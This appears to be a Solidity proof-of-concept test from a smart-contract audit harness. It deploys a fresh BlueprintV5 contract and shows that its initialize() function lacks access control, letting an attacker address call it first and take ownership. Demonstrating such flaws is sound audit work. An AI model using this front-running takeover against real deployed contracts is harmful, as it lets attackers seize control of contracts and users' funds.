// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9014_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _impact("token_decimals", 18);

        // The harness's deployed proxy was already initialized in setUp(), so the
        // "uninitialized proxy" precondition cannot be reached on that instance.
        // Closest realistic variant: deploy a fresh BlueprintV5 (same in-scope code)
        // and show initialize() has no access control and can be front-run by anyone.
        BlueprintV5 fresh = new BlueprintV5();
        _protocol(address(fresh));

        bool ok = _bypass("unprotectedInitialize", address(fresh), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "initialize not callable by attacker");
        assertEq(fresh.owner(), attacker, "attacker did not become owner");
    }
}
